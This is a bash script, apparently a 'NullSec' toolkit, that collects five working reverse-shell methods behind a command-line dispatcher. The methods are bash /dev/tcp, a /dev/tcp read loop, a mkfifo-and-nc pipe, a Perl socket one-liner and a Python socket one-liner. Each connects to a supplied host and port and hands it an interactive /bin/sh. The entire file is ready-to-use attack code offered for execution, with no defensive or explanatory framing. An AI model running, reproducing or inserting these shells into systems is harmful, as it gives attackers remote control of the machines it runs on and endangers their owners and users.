#!/bin/bash
# NullSec Bash Reverse Shell Collection
# Usage: Edit HOST/PORT and execute

# Method 1: Pure Bash
bash_reverse() {
    HOST="$1"
    PORT="$2"
    bash -i >& /dev/tcp/$HOST/$PORT 0>&1
}

# Method 2: With /dev/tcp
devtcp_reverse() {
    HOST="$1"
    PORT="$2"
    exec 5<>/dev/tcp/$HOST/$PORT
    cat <&5 | while read line; do $line 2>&5 >&5; done
}

# Method 3: Named pipe
fifo_reverse() {
    HOST="$1"
    PORT="$2"
    rm -f /tmp/f
    mkfifo /tmp/f
    cat /tmp/f | /bin/sh -i 2>&1 | nc $HOST $PORT > /tmp/f
    rm -f /tmp/f
}

# Method 4: Perl one-liner (if available)
perl_reverse() {
    HOST="$1"
    PORT="$2"
    perl -e "use Socket;\$i=\"$HOST\";\$p=$PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};"
}

# Method 5: Python one-liner (if available)
python_reverse() {
    HOST="$1"
    PORT="$2"
    python3 -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$HOST\",$PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])"
}

# Usage
if [ $# -lt 2 ]; then
    echo "NullSec Reverse Shell Collection"
    echo "Usage: $0 <HOST> <PORT> [method]"
    echo "Methods: bash, devtcp, fifo, perl, python"
    exit 1
fi

HOST="$1"
PORT="$2"
METHOD="${3:-bash}"

case "$METHOD" in
    bash)   bash_reverse "$HOST" "$PORT" ;;
    devtcp) devtcp_reverse "$HOST" "$PORT" ;;
    fifo)   fifo_reverse "$HOST" "$PORT" ;;
    perl)   perl_reverse "$HOST" "$PORT" ;;
    python) python_reverse "$HOST" "$PORT" ;;
    *)      echo "Unknown method: $METHOD" ;;
esac
